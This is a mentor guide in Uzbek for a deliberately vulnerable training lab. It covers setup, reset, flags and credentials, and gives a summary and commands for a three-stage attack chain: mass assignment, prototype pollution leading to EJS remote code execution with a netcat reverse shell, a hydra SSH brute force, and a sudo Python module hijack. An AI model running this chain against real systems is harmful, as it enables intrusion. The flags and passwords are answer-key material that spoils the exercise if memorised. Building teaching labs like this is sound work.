# 🧭 AETHER — Mentor qo'llanmasi

Labni ishga tushirish, boshqarish, o'quvchilarga berish va tekshirish bo'yicha to'liq yo'riqnoma.
Turi: **3 bosqichli boot2root** (web → SSH lateral → root) · Qiyinlik: **Hard**.

---

## 1. Ishga tushirish / to'xtatish

```bash
cd ~/aether-lab
docker compose up -d --build     # birinchi marta (qurib + yoqadi)
docker compose up -d             # keyingi safarlar
docker compose down              # to'xtatish
docker compose restart           # RESET (holatni tozalaydi)
```

- Web: **http://localhost:8080** · SSH: **localhost:2222**
- Boshqa mashinadan: `http://<SIZNING_IP>:8080` (va ssh `<IP>:2222`). IP: `ip a`.
- Holat/log: `docker ps --filter name=aether-lab` · `docker logs -f aether-lab`

---

## 2. RESET — har o'quvchidan keyin (muhim!)

Foothold `Object.prototype`ni ifloslantiradi, stage-3'da `/opt/aether/plugins`ga plugin
yoziladi, SSH sessiyalar qoladi. Toza holat:

```bash
docker compose restart
```

---

## 3. Flaglar va credlar (grading)

```
user.txt : MS{bl1nd_ej5_rc3_v1a_xlsx_pr0t0_p0llut10n_4nd_m4ss_4ss1gn}   (/home/web/user.txt)
root.txt : MS{ssh_l4t3r4l_th3n_sud0_py7h0n_m0dul3_h1j4ck_t0_r00t}        (/root/root.txt)
SSH user : nsaidov : Str4tusCloud729     (prefix bio'dan, PIN hydra bilan)
root pw  : Op5-R00t-Aether-2026!          (/root/.master.cred)
```

Flagni o'zgartirish: `flags/user.txt` / `flags/root.txt`ni tahrirlang → `docker compose up -d --build`.

---

## 4. Zaiflik zanjiri (qisqa)

```
STAGE 1 (web → user flag)
  register(viewer) → import 403 → PUT /api/settings {"role":"analyst"}   [MASS ASSIGNMENT]
  → .xlsx(__settings__) → ExcelJS PP → EJS RCE [BLIND] → teskari shell (web) → user.txt

STAGE 2 (web → oraliq user)
  ops-notes.md → Team sahifasida infra=nsaidov → bio: parol yarmi "Str4tusCloud" + 3-xonali PIN
  → hydra SSH brute → Str4tusCloud729 → ssh nsaidov@T:2222

STAGE 3 (oraliq user → root)
  sudo -l → python3 maintenance.py → /opt/aether/plugins import HIJACK (exploit yoziladi)
  → root sifatida /root/.master.cred o'qiladi → su root → root.txt
```

To'liq qadam-baqadam yechim: **`WALKTHROUGH.md`**.

---

## 5. Sahifalardagi yashirin izlar (recon easter-egg)

O'quvchiga aytmang — o'zi topsin. Lekin siz bilib turing:

- **CVE izlari:** `#/docs` va `#/pricing` sahifalari manbasida (DevTools → Elements / view-source)
  yashirin izohlar — `CVE-2026-128337` (Docs) va `CVE-2026-128336` (Pricing). Docs'da juda
  xira kichik `AE-SEC-128337` qatori ham bor.
- **Repo havolasi:** har bir ochiq sahifa **footer**ida yashirin "lab mirror" havolasi
  (`opacity:0`). Footer ustiga sichqoncha olib borilsa (hover) yoki matn tanlansa — chiqadi.

---

## 6. Tez tekshirish / o'zim yechish

```bash
cd ~/aether-lab/exploit

# STAGE 1 — foothold (reverse shell)
#   1-terminal:  nc -lvnp 4444
python3 make_xlsx.py <SIZNING_IP> 4444      # (kerak: pip install openpyxl)
bash run.sh http://localhost:8080           # register→analyst→upload (blind) → web shell
#   shell: cat /home/web/user.txt ; cat /var/www/aether/app/ops-notes.md

# STAGE 2 — lateral (SSH + hydra)
bash stage2_hydra.sh <TARGET> 2222          # → Str4tusCloud729
ssh -p 2222 nsaidov@<TARGET>                # parol: Str4tusCloud729

# STAGE 3 — root (sudo python module hijack), nsaidov sifatida:
cp stage3_plugin.py /opt/aether/plugins/aether_plugin.py
sudo /usr/bin/python3 /usr/local/sbin/maintenance.py   # → root parol
su root                                                # → cat /root/root.txt
```

---

## 7. O'quvchiga nima beriladi

- **Beriladi:** URL (`http://IP:8080`, ssh `:2222`) + **`TOPSHIRIQ.md`**.
- **Berilmaydi:** `WALKTHROUGH.md`, `MENTOR.md`, `exploit/`, `flags/`, `box/` (yechim/izohlar).
  Repo publik bo'lsa — buларni o'chiring yoki reponi **private** qiling.

---

## 8. Bir nechta o'quvchiga tarqatish

```bash
# alohida konteyner + web/ssh portlari
docker run -d --name aether-s1 -p 8081:3000 -p 2201:22 aether-lab-aether
docker run -d --name aether-s2 -p 8082:3000 -p 2202:22 aether-lab-aether
# tozalash: docker rm -f aether-s1 aether-s2

# boshqa mashinaga olib o'tish:
docker save aether-lab-aether | gzip > aether-lab.tar.gz
#   u yerda: docker load < aether-lab.tar.gz && docker run -d -p 8080:3000 -p 2222:22 aether-lab-aether
```

---

## 9. O'rgatiladigan mavzular

1. **Mass assignment** (CWE-915) — rol ko'tarish.
2. **Prototype Pollution → EJS RCE** (CVE-2026-128337 sinfi, blind, OOB shell).
3. **Lateral movement** — info leak + **hydra** SSH brute.
4. **sudo + Python module hijack** → root parolni o'qish.

---

## 10. Nosozliklar

| Holat | Yechim |
|---|---|
| Sayt ochilmadi | `docker logs aether-lab`; port band bo'lsa compose'da o'zgartiring |
| Import 403 | Avval analyst: `PUT /api/settings {"role":"analyst"}` (run.sh avtomat qiladi) |
| Foothold ishlamadi | Versiyalar pinned: `ejs@3.1.9`, `exceljs@4.4.0` (tegmang) |
| SSH ulanmayapti | Port **2222**; parol `Str4tusCloud729`; hydra sekin bo'lsa `-t 4` |
| Privesc ishlamadi | Plugin'ni nsaidov (ops) yozsin; `sudo -l` qoidani ko'rsatsin |
| Holat iflos | `docker compose restart` |

> ⚠️ Ataylab zaif mashina — faqat lab tarmog'ida; 8080/2222 ni internetga ochmang. Ishdan keyin `docker compose down`.
